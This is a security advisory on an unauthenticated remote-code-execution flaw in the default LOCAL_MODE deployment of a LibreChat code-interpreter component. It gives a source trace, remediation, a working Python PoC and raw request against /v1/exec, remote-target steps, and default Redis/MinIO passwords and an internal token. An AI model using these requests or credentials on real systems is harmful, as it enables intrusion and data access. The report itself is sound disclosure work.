# LibreChat Code Interpreter — Default `LOCAL_MODE` Enables Unauthenticated Remote Code Execution

Vulnerability type: Authentication bypass / unauthenticated remote code execution (CWE-306 / CWE-1188 / CWE-284)

Product: LibreChat official Code Interpreter component (LibreChat-AI/code-interpreter — the official code interpreter of LibreChat-AI/LibreChat; the LibreChat repository references it directly in `.github/workflows/agents-integration-tests.yml:136` and `.github/workflows/workspace-acceptance.yml:36`)

Affected version: code-interpreter main `c7bf37d6977dffcccc687e29c0b1514036c24e63` (2026-11-17, the commit used in the reproduction environment); the latest release `v1.29.5` (published 2026-12-22) was re-checked and its `docker-compose.yaml` still sets `LOCAL_MODE=${LOCAL_MODE:-true}` and publishes `3112:3112` — the issue is not fixed.

(SHA-256 of the audited source files (c7bf37d, GitHub blob / LF-normalized): `docker-compose.yaml` `1ae85ec41f6d0b84d63e41e294dfa2ef1e50c65c67273fe9a24851f9b242abf0`; `service/src/api-server.ts` `c2fd1ea62f019af2b05685467999eb983c3a4ede64d7bb85fc7b5a6896062986`; `service/src/auth/local.ts` `095ca9049b10f447640abec8eeb4f3da90ffa207f81bdfac219e862854cb467e`; `service/src/middleware/auth.ts` `c56f77e278b102228363e0027292e5bab893f6974cd8e4f4fddb1aa1737f898f`; `service/src/config.ts` `7f7806d3a6a44c4881d50f9749e57036a9eea5917282106c65b353f1249060bf`; `service/src/service/router.ts` `1dbd3ea8871164fa7305a816856e1f39d255307416f7e40734498cede608fb5d`; the local Windows checkout at `C:\A-Work\github项目\code-interpreter-c7bf37d6977dffcccc687e29c0b1514036c24e63\code-interpreter-c7bf37d6977dffcccc687e29c0b1514036c24e63` differs only in CRLF line endings — after stripping the trailing CR (0x0D) it is byte-identical to the hashes above, and all line numbers below match exactly.)

Prerequisites: the target is started with the official docker-compose (or the scalable variant of the same compose set) using the defaults — `LOCAL_MODE` is not explicitly set to `false` and the `3112` port mapping is unchanged; port `3112` is reachable from the attacker network. The attacker needs no account or credentials.

Proof-of-concept video: [Libchat.mp4](./Libchat.mp4) (original submission attachment `演示视频\Libchat.mp4`)

# Vendor proof:

LibreChat Code Interpreter official repository (LibreChat-AI/code-interpreter): https://github.com/LibreChat-AI/code-interpreter

LibreChat main repository (LibreChat-AI/LibreChat): https://github.com/LibreChat-AI/LibreChat

Official docker-compose (the affected file, identical on main / v1.29.5): https://github.com/LibreChat-AI/code-interpreter/blob/v1.29.5/docker-compose.yaml

Commit used for reproduction: https://github.com/LibreChat-AI/code-interpreter/tree/c7bf37d6977dffcccc687e29c0b1514036c24e63

> [Figure: LibreChat code-interpreter repository page — official docker-compose.yaml and port 3112]
>
> ![image-20261223202754771](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223202754771.png)

> [Figure: top of docker-compose.yaml — ports 3112:3112 and LOCAL_MODE=${LOCAL_MODE:-true} (GitHub blob page or local editor)]
>
> ![image-20261223202707620](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223202707620.png)

## 1. Vulnerability Description

The LibreChat Code Interpreter (LibreChat-AI/code-interpreter) is LibreChat's official code-execution component. Its official `docker-compose.yaml` publishes port `3112` of the `api` service to the host by default, and sets the authentication mode on both `api` and `service-worker` to `LOCAL_MODE=${LOCAL_MODE:-true}` — **unless `LOCAL_MODE=false` is set explicitly, the local development no-authentication mode is enabled by default**.

When `LOCAL_MODE=true`, `api-server.ts` mounts `localAuth` instead of `apiKeyAuth` on the `/v1` routes. `localAuth` performs no credential check at all: it calls `applyLocalPrincipal()` which assigns every request the fixed identity `userId=local-test-user`, `tenantId=local`, `principalSource=none`, `credentialId=local-test-key`, and then calls `next()`. An unauthenticated attacker can therefore `POST /v1/exec` and execute arbitrary code in the sandbox; and because all requests share the same principal (`local-test-user/local`), knowing a `session_id` is enough to read files produced by other executions through the file/workspace interfaces.

### 1.1 Default docker-compose: `3112:3112` + `LOCAL_MODE=${LOCAL_MODE:-true}`

```yaml
# docker-compose.yaml:1-11
services:
    api:
        build:
            context: .
            dockerfile: service/Dockerfile
            target: api
        container_name: api
        ports:
            - 3112:3112          # published on all host interfaces
        environment:
            - LOCAL_MODE=${LOCAL_MODE:-true}   # defaults to true when unset
```

`service-worker` is also started with `LOCAL_MODE=${LOCAL_MODE:-true}` (`docker-compose.yaml:62-69`). Besides `3112`, the default compose also publishes the following services to the host:

```yaml
# docker-compose.yaml:113-114   egress_gateway
        ports:
            - 3190:3190
# docker-compose.yaml:160-161   sandbox-runner
        ports:
            - 2000:2000
# docker-compose.yaml:212-213   file_server
        ports:
            - ${CODEAPI_FILE_SERVER_PORT:-13000}:3000
# docker-compose.yaml:234-235   redis
        ports:
            - ${CODEAPI_REDIS_PORT:-16379}:6379
# docker-compose.yaml:242-243   minio
        ports:
            - ${CODEAPI_MINIO_PORT:-19000}:9000
            - ${CODEAPI_MINIO_CONSOLE_PORT:-19001}:9001
```

> [Code screenshot C1] `docker-compose.yaml:1-11` — `api` service `ports: - 3112:3112` and `LOCAL_MODE=${LOCAL_MODE:-true}`
>
> [Code screenshot C2] `docker-compose.yaml:62-69` — `service-worker` also uses `LOCAL_MODE=${LOCAL_MODE:-true}`
>
> ![image-20261223202707620](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223202707620.png)

> [Code screenshot C3] `docker-compose.yaml:113-114, 160-161, 212-213, 234-235, 242-243` — the other ports published to the host by default
>
> ![image-20261223202909528](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223202909528.png)
>
> ![image-20261223202927747](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223202927747.png)
>
> ![image-20261223202944459](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223202944459.png)
>
> ![image-20261223203004766](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223203004766.png)

### 1.2 `LOCAL_MODE` parsing and auth-middleware selection

```typescript
// service/src/config.ts:306-308
export const env = {
  PORT: process.env.SERVICE_PORT ?? 3112,
  LOCAL_MODE: process.env.LOCAL_MODE === 'true',
```

```typescript
// service/src/api-server.ts:35, 46-66
const { LOCAL_MODE: isLocalMode } = env;

const app = express();
...
const v1 = Router();
...
v1.use('/bridge', bridgeRouter);
v1.use(isLocalMode ? localAuth : apiKeyAuth);

v1.use(workspaceToolsRouter);
v1.use('/hosted-apps', hostedAppRouter);
v1.use(serviceRouter);
v1.use(programmaticRouter);

app.use('/v1', v1);
```

`v1.use(isLocalMode ? localAuth : apiKeyAuth)` (line 59) is the single switch that chooses the authentication path: when `LOCAL_MODE=true`, the whole `/v1` router (including `/v1/exec`) goes through `localAuth`.

> [Code screenshot C4] `service/src/config.ts:306-308` — `LOCAL_MODE: process.env.LOCAL_MODE === 'true'`
>
> ![image-20261223203056352](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223203056352.png)

> [Code screenshot C5] `service/src/api-server.ts:35, 46-66` (focus on 58-59) — `v1.use(isLocalMode ? localAuth : apiKeyAuth)`
>
> ![image-20261223203121195](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223203121195.png)

### 1.3 `localAuth` lets every request through

```typescript
// service/src/auth/local.ts:1-24
import type { NextFunction, Response } from 'express';
import type { AuthenticatedRequest } from '../types';
import { applyPrincipal } from './principal';

export function applyLocalPrincipal(req: AuthenticatedRequest): void {
  req.planId = 'local-plan';
  /* Mirror the populate that prod auth does so sessionKey resolvers
   * have a stable userId while local mode bypasses external auth. */
  applyPrincipal(req, {
    userId: 'local-test-user',
    tenantId: 'local',
    principalSource: 'none',
    credentialId: 'local-test-key',
  });
}

export const localAuth = async (
  req: AuthenticatedRequest,
  _res: Response,
  next: NextFunction,
): Promise<void> => {
  applyLocalPrincipal(req);
  next();
};
```

`localAuth` reads neither `Authorization` nor `X-API-Key` and does not validate the source address; it writes the fixed principal and calls `next()`.

> [Code screenshot C6] `service/src/auth/local.ts:1-24` — `applyLocalPrincipal()` hardcodes `local-test-user` / `local` / `local-test-key`; `localAuth` calls `next()` directly
>
> ![image-20261223203154068](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223203154068.png)

### 1.4 `apiKeyAuth` also has a `LOCAL_MODE` bypass branch

Even if `/v1` were later switched to `apiKeyAuth` uniformly, it still lets requests through whenever `env.LOCAL_MODE === true`:

```typescript
// service/src/middleware/auth.ts:68-78
export const apiKeyAuth = async (
  req: AuthenticatedRequest,
  res: Response,
  next: NextFunction
): Promise<void | Response> => {
  if (env.LOCAL_MODE === true) {
    applyLocalPrincipal(req);
    logger.debug('CodeAPI local request authenticated', authLogMeta(req, { mode: 'local' }));
    next();
    return;
  }
```

> [Code screenshot C7] `service/src/middleware/auth.ts:68-78` — `if (env.LOCAL_MODE === true) { applyLocalPrincipal(req); ... next(); return; }`
>
> ![image-20261223203247714](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223203247714.png)

### 1.5 Code-execution entry point: `POST /v1/exec`

After authentication passes, `POST /exec` in `serviceRouter` reads `lang` and `code` from the request body and dispatches them to the execution queue (starting at `service/src/service/router.ts:171`):

```typescript
// service/src/service/router.ts:171-192
router.post('/exec', executionLimiter, async (req: t.AuthenticatedRequest, res) => {
  const principal = getPrincipalOrReject(req, res);
  if (!principal) return;
  const apiKeyId = getCredentialId(req);
  const userId = principal.userId;
  ...
  const body = req.body as t.RequestBody;
  const { user_id, lang: rawLang, code, files } = body;
  const language = resolveLanguage(rawLang);
  if (language == null) {
    return res.status(400).json({ error: `Unsupported language: ${rawLang}` });
  }
  ...
  // generate session_id, enqueue the job; return result when execution completes
  ...
  return res.status(200).json(result);   // :384
});
```

Under `LOCAL_MODE=true`, `getPrincipalOrReject(req, res)` sees the `local-test-user` principal pre-set by `localAuth`, so `/v1/exec` is completely open to anonymous requests.

> [Code screenshot C8] `service/src/service/router.ts:171-192` — `router.post('/exec', ...)` reads `lang` / `code`; no additional authentication
>
> ![image-20261223203338343](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223203338343.png)

> [Code screenshot C9] `service/src/service/router.ts:374-384` — waits for the job to finish and returns the result with `res.status(200).json(result)`
>
> ![image-20261223203401594](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223203401594.png)

### 1.6 Other insecure defaults shipped in the same compose file

The same default compose file also contains development weak passwords and a default internal token:

```yaml
# docker-compose.yaml:233     redis
        command: redis-server --requirepass localdev --appendonly yes
# docker-compose.yaml:248-249 minio
            - MINIO_ROOT_USER=minioadmin
            - MINIO_ROOT_PASSWORD=minioadmin
# docker-compose.yaml:54      api
            - CODEAPI_INTERNAL_SERVICE_TOKEN=${CODEAPI_INTERNAL_SERVICE_TOKEN:-localdev-internal-service-token}
# docker-compose.yaml:219-220 file_server
            - MINIO_ACCESS_KEY=minioadmin
            - MINIO_SECRET_KEY=minioadmin
```

In a default deployment, `16379` (Redis, password `localdev`), `13000` (file_server), `2000` (sandbox-runner), `3190` (egress_gateway) and `19000/19001` (MinIO, `minioadmin/minioadmin`) are published to the host as well, which together with LOCAL_MODE creates an exposure far beyond "local development".

> [Code screenshot C10] `docker-compose.yaml:233, 248-249, 54, 219-220` — default weak passwords / internal token (can be combined into one image)
>
> ![image-20261223203525948](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223203525948.png)
>
> ![image-20261223203545093](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223203545093.png)

### 1.7 Full trigger chain

```
Unauthenticated attacker
  │  POST http://TARGET:3112/v1/exec
  │  Content-Type: application/json
  │  {"lang":"bash","code":"id; hostname; echo API_OK"}
  ▼
docker-compose defaults: LOCAL_MODE=${LOCAL_MODE:-true} and ports 3112:3112
  ▼
service/src/config.ts:308   LOCAL_MODE = (process.env.LOCAL_MODE === 'true')
service/src/api-server.ts:35   isLocalMode = env.LOCAL_MODE  → true
service/src/api-server.ts:59   v1.use(isLocalMode ? localAuth : apiKeyAuth)
  ▼
service/src/auth/local.ts:17-24   localAuth → applyLocalPrincipal → next()
  │  fixed principal: userId=local-test-user / tenantId=local / credentialId=local-test-key
  ▼
service/src/service/router.ts:171  router.post('/exec')  → read lang/code → enqueue → sandbox execution
  ▼
HTTP 200 with session_id and stdout (inside the sandbox: uid=65534, hostname=sandbox)
```

In addition, all requests share the single principal `local-test-user/local`, so anyone who knows a `session_id` can access files produced by other executions through the file/workspace interfaces (cross-session file access).

## Exploit Script

Original submission note: `无exp，exp批量注册之后，进行后台手动打就行了` (no exp; batch-register first, then hit it manually from the web UI — `漏洞exp\README.txt`). The `PoC\poc_librechat_codeapi.py` below is a minimal verification script written against the `/v1/exec` endpoint at `service/src/service/router.ts:171` (Python 3.8+, standard library only; sends no authentication headers and a single POST):

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""LibreChat 代码解释器（LibreChat-AI/code-interpreter）LOCAL_MODE 认证绕过验证

用法：
    python poc_librechat_codeapi.py http://TARGET:3112
    python poc_librechat_codeapi.py http://TARGET:3112 "id; hostname; echo API_OK"

说明：
    向 POST /v1/exec 发送一次 {"lang":"bash","code":...} 请求，不带任何
    Authorization / X-API-Key。目标为官方 docker-compose 默认启动
    （LOCAL_MODE 未显式关闭）时，api 服务按 localAuth 放行并返回执行结果。
    依据源码：service/src/service/router.ts:171（POST /exec）。

依赖：Python 3.8+，仅标准库。
"""
import json
import sys
from urllib.request import ProxyHandler, Request, build_opener


def main():
    if len(sys.argv) < 2:
        print("用法: python poc_librechat_codeapi.py http://TARGET:3112 [code]")
        return 2
    base = sys.argv[1].rstrip("/")
    code = sys.argv[2] if len(sys.argv) > 2 else "id; hostname; echo API_OK"
    url = base + "/v1/exec"
    data = json.dumps({"lang": "bash", "code": code}).encode("utf-8")
    req = Request(
        url,
        data=data,
        method="POST",
        headers={
            "Content-Type": "application/json",
            "Accept": "application/json",
        },
    )
    opener = build_opener(ProxyHandler({}))  # 忽略环境变量代理
    try:
        with opener.open(req, timeout=120) as resp:
            body = resp.read().decode("utf-8", "replace")
            print("[+] POST %s -> HTTP %d" % (url, resp.status))
            print("[+] response: %s" % body[:4000])
    except Exception as e:
        print("[-] POST %s failed: %s: %s" % (url, type(e).__name__, e))
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

Minimal raw HTTP request (no script needed):

```
POST /v1/exec HTTP/1.1
Host: TARGET:3112
Content-Type: application/json
Content-Length: 56

{"lang":"bash","code":"whoami; hostname; id; echo API_OK"}
```

Expected response (HTTP 200, containing `session_id` and `stdout`):

```
{"session_id":"<nanoid>","stdout":"sandbox\nuid=65534 gid=65534 groups=65534\nAPI_OK\n", ...}
```

# Code Analysis

## 1. Data flow

```
Unauthenticated attacker
  │  POST /v1/exec   {"lang":"bash","code":"id; hostname; echo API_OK"}
  │  (no Authorization / X-API-Key)
  ▼
docker-compose.yaml:9   port 3112 published on all host interfaces
docker-compose.yaml:11  LOCAL_MODE=${LOCAL_MODE:-true}  → LOCAL_MODE=true inside the api container
  ▼
service/src/config.ts:308           env.LOCAL_MODE = true
service/src/api-server.ts:35        isLocalMode = true
service/src/api-server.ts:59        v1.use(localAuth)            ← instead of apiKeyAuth
  ▼
service/src/auth/local.ts:17-24     localAuth(req, _res, next)
service/src/auth/local.ts:5-15        applyLocalPrincipal(req)
                                        userId=local-test-user, tenantId=local,
                                        principalSource=none, credentialId=local-test-key
                                      next()                        ← no credential check
  ▼
service/src/service/router.ts:171    router.post('/exec', executionLimiter, ...)
  │  body.lang / body.code come from the attacker
  │  router.ts:273  const session_id = nanoid()
  │  router.ts:280  recordSessionOwnership(connection, session_id, sessionKey)
  ▼
BullMQ queue → service-worker / sandbox-runner executes in the sandbox
  ▼
router.ts:384  res.status(200).json(result)  → returns session_id and stdout
  ▼
Attacker gets command output from the sandbox (uid=65534, hostname=sandbox)
```

## 2. Why the default configuration triggers it

- `docker-compose.yaml:11` uses shell default-value syntax `${LOCAL_MODE:-true}`: unless the operator explicitly sets `LOCAL_MODE=false` in `.env` or the `docker compose` environment, `LOCAL_MODE` inside the container is `true`;
- `docker-compose.yaml:8-9` publishes the `api` service as `3112:3112` on all host interfaces (not `127.0.0.1:3112:3112`);
- The server has no "refuse to listen on a non-loopback address when LOCAL_MODE=true" protection, and `localAuth` does not check `req.ip` / `remoteAddress` either;
- Therefore an instance started with the official compose defaults is: **anyone who can reach 3112 can execute code without authentication**.

## 3. Authentication-bypass details

- `api-server.ts:59` chooses between `localAuth` and `apiKeyAuth` with a ternary expression; the entire `/v1` router (`/v1/exec`, file/workspace endpoints, etc.) shares this middleware;
- `localAuth` (`auth/local.ts:17-24`) consists of just `applyLocalPrincipal(req); next();`: it reads no request headers, checks no session and validates no source address;
- `applyLocalPrincipal` (`auth/local.ts:5-15`) hardcodes `userId='local-test-user'`, `tenantId='local'`, `principalSource='none'`, `credentialId='local-test-key'`; every request shares the same principal;
- `apiKeyAuth` in `middleware/auth.ts:73-78` also keeps an `env.LOCAL_MODE === true` pass-through branch, so even if the mounting point is changed, the bypass still works as long as `LOCAL_MODE` remains true;
- In normal mode (`LOCAL_MODE=false`) `apiKeyAuth` should validate `Authorization: Bearer` (LibreChat JWT) or a synthetic token; the local-development switch short-circuits the entire authentication chain.

## 4. Arbitrary code execution and cross-session file access

- `/v1/exec` accepts `lang` (`bash` / `python`, etc.) and `code`; the job is dispatched to `sandbox-runner` and the result is returned by `res.status(200).json(result)`; the local reproduction returned `uid=65534 gid=65534 groups=65534`, `hostname=sandbox`;
- Each execution generates `session_id = nanoid()` and writes the `session_id → sessionKey` ownership mapping into Redis (`session-ownership.ts:48`); subsequent download/workspace endpoints compare `sessionKey` via `authorizeSessionOwnership`;
- Under LOCAL_MODE every request's `sessionKey` comes from the same `local-test-user/local` principal, so **as long as one knows a `session_id` from an execution, any anonymous request passes the ownership check as the same "owner"** and can read/overwrite files produced by other executions (cross-session file access);
- Container/sandbox escape was not verified in this report; the impact is arbitrary code execution inside the sandbox plus cross-session read/write of workspace files.

## 5. Exposure shipped by the same compose file

- `16379` Redis (`requirepass localdev`, `docker-compose.yaml:233`), `13000` file_server (MinIO `minioadmin/minioadmin`, `:219-220`), `2000` sandbox-runner, `3190` egress_gateway and the `19000/19001` MinIO console are all published to the host by default;
- The internal service token `CODEAPI_INTERNAL_SERVICE_TOKEN` defaults to `localdev-internal-service-token` (`:54`, etc.);
- Combined with LOCAL_MODE, these make the "default deployment" directly an externally exploitable code-execution entry point.

## 6. Root cause

1. The official docker-compose ships the "local development, no authentication" switch `LOCAL_MODE=${LOCAL_MODE:-true}` as the default and maps `3112` to all host interfaces;
2. When `LOCAL_MODE=true`, `api-server.ts:59` replaces `apiKeyAuth` with `localAuth`; `localAuth` unconditionally lets every request through with a fixed principal and imposes no source-address restriction;
3. `apiKeyAuth` also keeps a LOCAL_MODE pass-through branch, so authentication is completely short-circuited while the switch is on;
4. The default compose also contains weak Redis/MinIO passwords and a default internal token, and publishes several internal service ports;
5. The server does not validate at startup the case "LOCAL_MODE enabled while listening on a non-loopback address".

## 7. Remediation

1. Change the official compose default to `LOCAL_MODE=${LOCAL_MODE:-false}` and document LOCAL_MODE as local-development-only;
2. At startup, if `LOCAL_MODE=true` and the listen address is not `127.0.0.1/::1`, refuse to start or force the authenticated mode;
3. Add a source check in `localAuth`/`applyLocalPrincipal` (loopback `req.ip` only), or require `CODEAPI_INTERNAL_SERVICE_TOKEN`/JWT;
4. Do not publish `3112` (nor `13000`/`16379`/`19000`/`19001`/`2000`/`3190`) to the host by default — keep them reachable only inside the container network; expose only the entry point authenticated by the LibreChat main application;
5. Remove the weak default Redis/MinIO passwords and the default internal token from the compose file; make them mandatory with no fallback;
6. Delete the LOCAL_MODE pass-through branch from `apiKeyAuth`, or restrict it to loopback requests.

# Affected Versions and Distribution Verification

| Item | Value |
|------|-------|
| Product | LibreChat official Code Interpreter component (LibreChat-AI/code-interpreter) |
| LibreChat repository | https://github.com/LibreChat-AI/LibreChat (47,484 stars / 9,790 forks as of 2026-11-24) |
| Reproduction commit | code-interpreter main `c7bf37d6977dffcccc687e29c0b1514036c24e63` (2026-11-17) |
| Latest release re-check | `v1.29.5` (2026-12-22): `docker-compose.yaml:9` is still `- 3112:3112`, `:11` is still `- LOCAL_MODE=${LOCAL_MODE:-true}` — not fixed |
| Default ports | 3112 (api) — mapped to the host by the official docker-compose; 3190 / 2000 / 13000 / 16379 / 19000 / 19001 are also published |
| Key defaults | `LOCAL_MODE=${LOCAL_MODE:-true}` (api and service-worker), `REDIS_PASSWORD=localdev`, `MINIO_ROOT_USER/PASSWORD=minioadmin`, `CODEAPI_INTERNAL_SERVICE_TOKEN=localdev-internal-service-token` |
| Reproduction environment | Local: rootless Docker; `api` container `LOCAL_MODE=true`, `127.0.0.1:3112`; sandbox-runner `2000`; Redis `16379` |
| Official status | code-interpreter is an official LibreChat component; the LibreChat repository CI (`.github/workflows/agents-integration-tests.yml:136`, `workspace-acceptance.yml:36`) checks out this repository directly |

[First 11 lines of docker-compose.yaml in the latest release v1.29.5 (or the GitHub blob page) — still `LOCAL_MODE=${LOCAL_MODE:-true}` and `3112:3112`]

Conclusion: **the official default docker-compose deployment is in an "unauthenticated code execution" state**; as of the latest release `v1.29.5` (2026-12-22) the defaults have still not been changed.

# Reproduction Steps and Evidence

Environment and prerequisites: local reproduction (existing record): LibreChat code-interpreter main `c7bf37d`, rootless Docker; `api` container `LOCAL_MODE=true`, `127.0.0.1:3112`; `sandbox-runner` 2000; Redis 16379. Starting with the official compose defaults yields the same configuration.

1. Start with the official docker-compose

```
git clone https://github.com/LibreChat-AI/code-interpreter.git
cd code-interpreter
git checkout c7bf37d6977dffcccc687e29c0b1514036c24e63
docker compose up -d
docker compose ps
```

Expected: the `api` container maps `0.0.0.0:3112->3112/tcp`, and `api.environment` in `docker compose config` contains `LOCAL_MODE=true`.

2. Send an unauthenticated execution request

```
POST http://127.0.0.1:3112/v1/exec HTTP/1.1
Content-Type: application/json

{"lang":"bash","code":"whoami; hostname; id; echo API_OK"}
```

(or:

```
python poc_librechat_codeapi.py http://127.0.0.1:3112 "whoami; hostname; id; echo API_OK"
```

)

Expected: HTTP 200 containing `session_id` and `stdout`:

```
sandbox
uid=65534 gid=65534 groups=65534
API_OK
```

3. Check the api logs

Expected: the `api` log prints `LOCAL MODE - Authentication bypassed`, and the request is logged as `userId=local-test-user` (local reproduction record).

4. Cross-session file access (from source code)

Under LOCAL_MODE all requests share the `local-test-user/local` principal; given the `session_id` of an execution, the same file/workspace endpoints can access its outputs (`session-ownership.ts` compares only `sessionKey`, and all anonymous requests have the same `sessionKey`). If the 13000 file_server or 16379 Redis are also exposed per the compose file, the default credentials (`localdev` / `minioadmin`) give direct access to the corresponding storage.

5. Exploiting a remote target (3112 directly reachable)

This is the same endpoint as the local reproduction in step 2, only replacing `127.0.0.1:3112` with the target's `IP:3112`: when the target is started with the official code-interpreter docker-compose and `3112` (or `3112-3119` for the scalable variant) is directly reachable from the attacker network, `POST http://TARGET_IP:3112/v1/exec` works without any token. For probing, first send `GET http://TARGET_IP:3112/v1/health` (an empty 200 response means the service is reachable).

6. **Exploiting through the LibreChat Web front end (3080/443)**

The application's routes are `/api/*` and there is no `/v1/exec`; it calls code-interpreter internally on the server side (`api/server/services/Files/Code/process.js:1068`).

![image-20261223204847669](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223204847669.png)

Calling code-interpreter from the Web UI requires a logged-in session and the instance having the code interpreter feature enabled.

Registered through the previous vulnerability

![image-20261223204935745](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223204935745.png)

Add the code-execution capability

![image-20261223205116558](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223205116558.png)

![image-20261223205216385](./LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets/image-20261223205216385.png)

**Evidence files**:

```
PoC\poc_librechat_codeapi.py                 minimal verification script (added in this report, based on the router.ts:171 endpoint)
Libchat.mp4                                  reproduction video (original submission 演示视频\Libchat.mp4)
report\LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.md   this report
report\LibreChat_Code_Interpreter_LOCAL_MODE_AuthBypass_RCE_EN.assets\   screenshots (including code-location screenshots, see screenshot checklist)
```

**Note**: the code screenshots in the body are annotated with source file and line numbers (code-interpreter `c7bf37d`; the `v1.29.5` compose file is the same), and are provided under the same names in the `assets` directory.

# References

1. LibreChat Code Interpreter repository: https://github.com/LibreChat-AI/code-interpreter

2. Official docker-compose (v1.29.5): https://github.com/LibreChat-AI/code-interpreter/blob/v1.29.5/docker-compose.yaml

3. librechat-jwt auth middleware: https://github.com/LibreChat-AI/code-interpreter/blob/c7bf37d6977dffcccc687e29c0b1514036c24e63/service/src/middleware/auth.ts

4. Local no-authentication middleware: https://github.com/LibreChat-AI/code-interpreter/blob/c7bf37d6977dffcccc687e29c0b1514036c24e63/service/src/auth/local.ts

5. Express middleware: https://expressjs.com/en/guide/using-middleware.html

6. CWE-306: Missing Authentication for Critical Function: https://cwe.mitre.org/data/definitions/306.html

7. CWE-1188: Insecure Default Initialization of Resource: https://cwe.mitre.org/data/definitions/1188.html

8. CWE-284: Improper Access Control: https://cwe.mitre.org/data/definitions/284.html
